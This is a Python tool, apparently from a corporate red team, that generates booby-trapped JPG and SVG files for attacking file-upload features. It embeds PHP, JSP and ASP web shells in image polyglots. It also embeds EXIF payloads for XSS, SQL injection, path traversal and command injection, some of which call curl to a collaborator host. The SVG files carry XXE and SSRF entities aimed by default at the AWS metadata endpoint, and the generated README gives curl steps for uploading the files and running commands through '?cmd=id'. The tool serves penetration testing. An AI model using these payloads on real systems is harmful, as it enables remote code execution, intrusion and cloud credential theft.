#!/usr/local/bin/python3
"""
Malicious Image Generator
Genera imágenes JPG con diversos payloads para testing de file upload
Similar a malicious-pdf pero para imágenes
"""

import os
import sys
import argparse
from PIL import Image
import piexif
from io import BytesIO

def print_table(headers, rows):
    """Imprime tabla formateada en terminal"""
    # Calcular anchos de columna
    col_widths = [len(h) for h in headers]
    for row in rows:
        for i, cell in enumerate(row):
            col_widths[i] = max(col_widths[i], len(str(cell)))
    
    # Imprimir header
    header_line = " | ".join(h.ljust(col_widths[i]) for i, h in enumerate(headers))
    print(header_line)
    print("-" * len(header_line))
    
    # Imprimir filas
    for row in rows:
        print(" | ".join(str(cell).ljust(col_widths[i]) for i, cell in enumerate(row)))

def check_permissions(output_dir):
    """Verifica permisos de escritura en el directorio"""
    try:
        # Intentar crear el directorio si no existe
        os.makedirs(output_dir, exist_ok=True)
        
        # Verificar permisos de escritura
        test_file = os.path.join(output_dir, '.permission_test')
        with open(test_file, 'w') as f:
            f.write('test')
        os.remove(test_file)
        return True
    except PermissionError:
        return False
    except Exception as e:
        print(f"Error checking permissions: {e}")
        return False

class MaliciousImageGenerator:
    def __init__(self, output_dir="malicious-images", collaborator_url=None):
        self.output_dir = output_dir
        self.collaborator_url = collaborator_url or "http://169.254.169.254/latest/meta-data/"
        os.makedirs(output_dir, exist_ok=True)
        
    def create_base_image(self, width=100, height=100, color=(255, 255, 255)):
        """Crea una imagen base simple"""
        return Image.new('RGB', (width, height), color)
    
    def add_exif_payload(self, image, payload_type, custom_payload=None):
        """Añade payload en metadatos EXIF"""
        exif_dict = {
            "0th": {},
            "Exif": {},
            "GPS": {},
            "1st": {},
            "thumbnail": None
        }
        
        payloads = {
            "xss": "<script>alert('XSS')</script>",
            "ssrf": self.collaborator_url,
            "xxe": f"<?xml version='1.0'?><!DOCTYPE foo [<!ENTITY xxe SYSTEM '{self.collaborator_url}'>]><foo>&xxe;</foo>",
            "command_injection": f"'; curl {self.collaborator_url}; echo '",
            "path_traversal": "../../../etc/passwd",
            "sql_injection": "' OR '1'='1",
            "ldap_injection": "*)(uid=*))(|(uid=*",
            "php_code": f"<?php system('curl {self.collaborator_url}'); ?>",
            "jsp_code": f"<% Runtime.getRuntime().exec(\"curl {self.collaborator_url}\"); %>",
            "custom": custom_payload or "Custom Payload"
        }
        
        payload = payloads.get(payload_type, payloads["custom"])
        
        # Inyectar en múltiples campos EXIF
        exif_dict["0th"][piexif.ImageIFD.Artist] = payload.encode('utf-8')
        exif_dict["0th"][piexif.ImageIFD.Copyright] = payload.encode('utf-8')
        exif_dict["0th"][piexif.ImageIFD.ImageDescription] = payload.encode('utf-8')
        exif_dict["Exif"][piexif.ExifIFD.UserComment] = payload.encode('utf-8')
        
        return piexif.dump(exif_dict)
    
    def generate_polyglot(self, image, code_type="php"):
        """Genera polyglot (imagen + código)"""
        code_payloads = {
            "php": b"<?php system($_GET['cmd']); ?>",
            "jsp": b"<% Runtime.getRuntime().exec(request.getParameter(\"cmd\")); %>",
            "asp": b"<% eval request(\"cmd\") %>",
            "html": b"<script>alert(document.domain)</script>",
        }
        
        # Guardar imagen en buffer
        buffer = BytesIO()
        image.save(buffer, format='JPEG')
        img_bytes = buffer.getvalue()
        
        # Añadir código al final
        code = code_payloads.get(code_type, code_payloads["php"])
        return img_bytes + b"\n" + code
    
    def generate_all_tests(self):
        """Genera todas las variantes de test"""
        tests = []
        
        # 1. EXIF Payloads
        exif_tests = [
            ("xss", "XSS in EXIF"),
            ("ssrf", "SSRF in EXIF"),
            ("xxe", "XXE in EXIF"),
            ("command_injection", "Command Injection in EXIF"),
            ("path_traversal", "Path Traversal in EXIF"),
            ("sql_injection", "SQL Injection in EXIF"),
            ("ldap_injection", "LDAP Injection in EXIF"),
            ("php_code", "PHP Code in EXIF"),
            ("jsp_code", "JSP Code in EXIF"),
        ]
        
        for idx, (payload_type, description) in enumerate(exif_tests, 1):
            img = self.create_base_image()
            exif_bytes = self.add_exif_payload(img, payload_type)
            
            output = BytesIO()
            img.save(output, format='JPEG', exif=exif_bytes)
            
            filename = f"test{idx:02d}_exif_{payload_type}.jpg"
            filepath = os.path.join(self.output_dir, filename)
            
            with open(filepath, 'wb') as f:
                f.write(output.getvalue())
            
            # Instrucciones específicas por tipo de payload
            instructions = {
                "xss": "Upload normally. Check if EXIF reflected in response",
                "ssrf": "Upload normally. Check Burp Collaborator for HTTP requests",
                "xxe": "Upload normally. Check Burp Collaborator for DNS/HTTP requests",
                "command_injection": "Upload normally. Check Burp Collaborator for curl requests",
                "path_traversal": "Upload normally. Verify if saved in different path",
                "sql_injection": "Upload normally. Check response for SQL errors",
                "ldap_injection": "Upload normally. Check response for LDAP errors",
                "php_code": "Upload normally. Check Burp Collaborator for curl requests",
                "jsp_code": "Upload normally. Check Burp Collaborator for curl requests",
            }
            
            tests.append({
                "id": idx,
                "filename": filename,
                "type": "EXIF Injection",
                "payload": payload_type,
                "description": description,
                "instructions": instructions.get(payload_type, "Upload normally")
            })
        
        # 2. Polyglot Files
        polyglot_tests = [
            ("php", "JPG + PHP Polyglot"),
            ("jsp", "JPG + JSP Polyglot"),
            ("asp", "JPG + ASP Polyglot"),
            ("html", "JPG + HTML Polyglot"),
        ]
        
        base_idx = len(tests)
        for idx, (code_type, description) in enumerate(polyglot_tests, base_idx + 1):
            img = self.create_base_image()
            polyglot_bytes = self.generate_polyglot(img, code_type)
            
            filename = f"test{idx:02d}_polyglot_{code_type}.jpg"
            filepath = os.path.join(self.output_dir, filename)
            
            with open(filepath, 'wb') as f:
                f.write(polyglot_bytes)
            
            tests.append({
                "id": idx,
                "filename": filename,
                "type": "Polyglot File",
                "payload": code_type,
                "description": description,
                "instructions": f"Upload normally. Access as {code_type.upper()}: /uploads/{filename}?cmd=id"
            })
        
        # 3. Extension Bypass
        bypass_extensions = [
            ("jpg.php", "Double Extension"),
            ("jpg.jsp", "Double Extension JSP"),
            ("jpg.asp", "Double Extension ASP"),
            ("jpg%00.php", "Null Byte Injection"),
            ("jpg;.php", "Semicolon Bypass"),
        ]
        
        base_idx = len(tests)
        for idx, (ext, description) in enumerate(bypass_extensions, base_idx + 1):
            img = self.create_base_image()
            exif_bytes = self.add_exif_payload(img, "php_code")
            
            output = BytesIO()
            img.save(output, format='JPEG', exif=exif_bytes)
            
            filename = f"test{idx:02d}_bypass.{ext}"
            filepath = os.path.join(self.output_dir, filename)
            
            with open(filepath, 'wb') as f:
                f.write(output.getvalue())
            
            tests.append({
                "id": idx,
                "filename": filename,
                "type": "Extension Bypass",
                "payload": ext,
                "description": description,
                "instructions": f"In Burp, change filename to: {ext}"
            })
        
        # 4. Content-Type Mismatch
        # Estos se generan como JPG normal pero se deben subir con Content-Type diferente
        mismatch_types = [
            ("image/png", "JPG as PNG"),
            ("image/gif", "JPG as GIF"),
            ("application/pdf", "JPG as PDF"),
            ("text/html", "JPG as HTML"),
        ]
        
        base_idx = len(tests)
        for idx, (content_type, description) in enumerate(mismatch_types, base_idx + 1):
            img = self.create_base_image()
            exif_bytes = self.add_exif_payload(img, "xss")
            
            output = BytesIO()
            img.save(output, format='JPEG', exif=exif_bytes)
            
            filename = f"test{idx:02d}_mismatch_{content_type.replace('/', '_')}.jpg"
            filepath = os.path.join(self.output_dir, filename)
            
            with open(filepath, 'wb') as f:
                f.write(output.getvalue())
            
            tests.append({
                "id": idx,
                "filename": filename,
                "type": "Content-Type Mismatch",
                "payload": content_type,
                "description": f"{description} (Upload with Content-Type: {content_type})",
                "instructions": f"In Burp, change Content-Type to: {content_type}"
            })
        
        # 5. Large File (DoS)
        img = self.create_base_image(5000, 5000)
        filename = f"test{len(tests)+1:02d}_dos_large_file.jpg"
        filepath = os.path.join(self.output_dir, filename)
        img.save(filepath, format='JPEG', quality=100)
        
        tests.append({
            "id": len(tests) + 1,
            "filename": filename,
            "type": "DoS",
            "payload": "Large File (5000x5000)",
            "description": "Large image for DoS testing",
            "instructions": "Upload normally. Monitor response time and resource usage"
        })
        
        # 6. Malformed EXIF
        img = self.create_base_image()
        filename = f"test{len(tests)+1:02d}_malformed_exif.jpg"
        filepath = os.path.join(self.output_dir, filename)
        
        # Crear EXIF malformado
        malformed_exif = b"Exif\x00\x00" + b"\xFF" * 1000
        
        output = BytesIO()
        img.save(output, format='JPEG')
        img_bytes = output.getvalue()
        
        # Insertar EXIF malformado
        with open(filepath, 'wb') as f:
            f.write(img_bytes[:2])  # SOI marker
            f.write(b"\xFF\xE1")  # APP1 marker
            f.write(len(malformed_exif).to_bytes(2, 'big'))
            f.write(malformed_exif)
            f.write(img_bytes[2:])  # Resto de la imagen
        
        tests.append({
            "id": len(tests) + 1,
            "filename": filename,
            "type": "Malformed",
            "payload": "Malformed EXIF",
            "description": "Malformed EXIF data for parser testing",
            "instructions": "Upload normally. Check for 500 error or parser crash"
        })
        
        return tests
    
    def generate_svg_tests(self):
        """Genera tests SVG (XXE, XSS)"""
        svg_tests = []
        
        # SVG con XXE
        svg_xxe = f'''<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "{self.collaborator_url}" > ]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg">
  <text font-size="16" x="0" y="16">&xxe;</text>
</svg>'''
        
        filename = "test_svg_xxe.svg"
        filepath = os.path.join(self.output_dir, filename)
        with open(filepath, 'w') as f:
            f.write(svg_xxe)
        
        svg_tests.append({
            "filename": filename,
            "type": "SVG XXE",
            "description": "SVG with XXE payload",
            "instructions": "Upload as image. Check Burp Collaborator for DNS/HTTP requests"
        })
        
        # SVG con XSS
        svg_xss = '''<?xml version="1.0" standalone="no"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<svg version="1.1" baseProfile="full" xmlns="http://www.w3.org/2000/svg">
  <rect width="300" height="100" style="fill:rgb(0,0,255);stroke-width:3;stroke:rgb(0,0,0)" />
  <script type="text/javascript">
    alert(document.domain);
  </script>
</svg>'''
        
        filename = "test_svg_xss.svg"
        filepath = os.path.join(self.output_dir, filename)
        with open(filepath, 'w') as f:
            f.write(svg_xss)
        
        svg_tests.append({
            "filename": filename,
            "type": "SVG XSS",
            "description": "SVG with XSS payload",
            "instructions": "Upload as image. Access directly: /uploads/test_svg_xss.svg"
        })
        
        # SVG con SSRF
        svg_ssrf = f'''<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [
  <!ENTITY ssrf SYSTEM "{self.collaborator_url}">
]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg">
  <text font-size="16" x="0" y="16">&ssrf;</text>
</svg>'''
        
        filename = "test_svg_ssrf.svg"
        filepath = os.path.join(self.output_dir, filename)
        with open(filepath, 'w') as f:
            f.write(svg_ssrf)
        
        svg_tests.append({
            "filename": filename,
            "type": "SVG SSRF",
            "description": "SVG with SSRF payload",
            "instructions": "Upload as image. Check Burp Collaborator for HTTP requests"
        })
        
        return svg_tests
    
    def generate_report(self, tests, svg_tests):
        """Genera reporte en Markdown"""
        report = f"""# Malicious Image Generator - Test Report

## 📊 Summary

- **Total JPG Tests:** {len(tests)}
- **Total SVG Tests:** {len(svg_tests)}
- **Output Directory:** `{self.output_dir}/`
- **Collaborator URL:** `{self.collaborator_url}`

---

## 🖼️ JPG Tests Generated

| ID | Filename | Type | Payload | Instrucciones |
|----|----------|------|---------|---------------|
"""
        
        for test in tests:
            report += f"| {test['id']} | `{test['filename']}` | {test['type']} | {test['payload']} | {test['instructions']} |\n"
        
        report += "\n---\n\n## 🎨 SVG Tests Generated\n\n"
        report += "| Filename | Type | Instrucciones |\n"
        report += "|----------|------|---------------|\n"
        
        for test in svg_tests:
            report += f"| `{test['filename']}` | {test['type']} | {test['instructions']} |\n"
        
        report += """
---

## 🔧 Usage Instructions

### 1. Basic Upload Test
```bash
# Upload con curl
curl -X POST "https://target.com/upload" \\
  -F "file=@malicious-images/test01_exif_xss.jpg" \\
  -H "Content-Type: multipart/form-data"
```

### 2. Content-Type Mismatch Test
```bash
# Cambiar Content-Type en Burp Suite
Content-Type: image/png  # Pero subir .jpg
```

### 3. Filename Bypass Test
```bash
# En Burp, modificar filename:
Content-Disposition: form-data; name="file"; filename="../../shell.jpg"
```

### 4. Polyglot Test
```bash
# Subir polyglot y acceder como PHP
curl "https://target.com/uploads/test10_polyglot_php.jpg?cmd=id"
```

---

## 📝 Testing Checklist

- [ ] Test EXIF injection payloads (test01-09)
- [ ] Test polyglot files (test10-13)
- [ ] Test extension bypass (test14-18)
- [ ] Test Content-Type mismatch (test19-22)
- [ ] Test DoS with large file (test23)
- [ ] Test malformed EXIF (test24)
- [ ] Test SVG XXE
- [ ] Test SVG XSS
- [ ] Test SVG SSRF
- [ ] Test filename path traversal
- [ ] Test double extension bypass
- [ ] Test null byte injection

---

## 🎯 Expected Vulnerabilities

1. **Unrestricted File Upload** - Acepta cualquier tipo de archivo
2. **EXIF Injection** - Procesa metadatos sin sanitización
3. **XXE** - Parsea XML en SVG sin deshabilitar entidades externas
4. **XSS** - Renderiza SVG sin sanitización
5. **SSRF** - Procesa URLs en metadatos
6. **Path Traversal** - No valida filename
7. **Extension Bypass** - Validación débil de extensiones
8. **Content-Type Bypass** - Confía en Content-Type del cliente
9. **DoS** - No limita tamaño de archivo
10. **RCE** - Ejecuta polyglot files como código

---

**Generated by:** Malicious Image Generator  
**Author:** Red Team Falabella  
**Date:** {os.popen('date').read().strip()}
"""
        
        report_path = os.path.join(self.output_dir, "README.md")
        with open(report_path, 'w') as f:
            f.write(report)
        
        return report_path

def main():
    parser = argparse.ArgumentParser(
        description='Malicious Image Generator - Generate images with payloads for file upload testing',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Examples:
  %(prog)s                                    # Interactive mode
  %(prog)s -o output-dir                      # Specify output directory
  %(prog)s -c https://burp.oastify.com        # With Burp Collaborator
  %(prog)s -o test -c https://burp.oastify.com # Both parameters
  
Generated test types:
  - EXIF Injection (XSS, SSRF, XXE, SQLi, etc.)
  - Polyglot Files (JPG+PHP, JPG+JSP, etc.)
  - Extension Bypass (double extension, null byte)
  - Content-Type Mismatch
  - SVG (XXE, XSS, SSRF)
  - DoS and malformed EXIF

More info: cat MALICIOUS_IMAGE_GENERATOR.md
        '''
    )
    
    parser.add_argument(
        '-o', '--output',
        default='malicious-images',
        help='Output directory (default: malicious-images)'
    )
    
    parser.add_argument(
        '-c', '--collaborator',
        help='Burp Collaborator URL (e.g., https://xxx.oastify.com)'
    )
    
    parser.add_argument(
        '-q', '--quiet',
        action='store_true',
        help='Quiet mode (no interactive prompts)'
    )
    
    args = parser.parse_args()
    
    # Validar permisos primero
    if not check_permissions(args.output):
        print(f"ERROR: Insufficient permissions to write to '{args.output}/'")
        print(f"Please run: sudo chown -R $USER '{args.output}' or choose a different directory")
        sys.exit(1)
    
    if not args.quiet:
        print("Malicious Image Generator")
        print("-" * 40)
    
    # Determinar URL del Collaborator
    collaborator_url = args.collaborator
    
    if not collaborator_url and not args.quiet:
        collaborator_url = input("Burp Collaborator URL (Enter for AWS metadata): ").strip()
    
    if not collaborator_url:
        collaborator_url = "http://169.254.169.254/latest/meta-data/"
    else:
        if not collaborator_url.startswith(('http://', 'https://')):
            collaborator_url = 'https://' + collaborator_url
    
    if not args.quiet:
        print(f"Collaborator: {collaborator_url}")
        print(f"Output: {args.output}/")
        print()
    
    generator = MaliciousImageGenerator(args.output, collaborator_url)
    
    tests = generator.generate_all_tests()
    svg_tests = generator.generate_svg_tests()
    report_path = generator.generate_report(tests, svg_tests)
    
    if not args.quiet:
        # Mostrar tabla de JPG tests
        print("\nJPG Tests Generated:")
        print("=" * 120)
        jpg_headers = ["ID", "Filename", "Type", "Payload", "Instructions"]
        jpg_rows = [[t['id'], t['filename'], t['type'], t['payload'], t['instructions']] for t in tests]
        print_table(jpg_headers, jpg_rows)
        
        # Mostrar tabla de SVG tests
        print("\n\nSVG Tests Generated:")
        print("=" * 120)
        svg_headers = ["Filename", "Type", "Instructions"]
        svg_rows = [[t['filename'], t['type'], t['instructions']] for t in svg_tests]
        print_table(svg_headers, svg_rows)
        
        print(f"\n\nSummary:")
        print(f"  Total files: {len(tests) + len(svg_tests)}")
        print(f"  Output directory: {args.output}/")
        print(f"  Report saved: {report_path}")

if __name__ == "__main__":
    main()
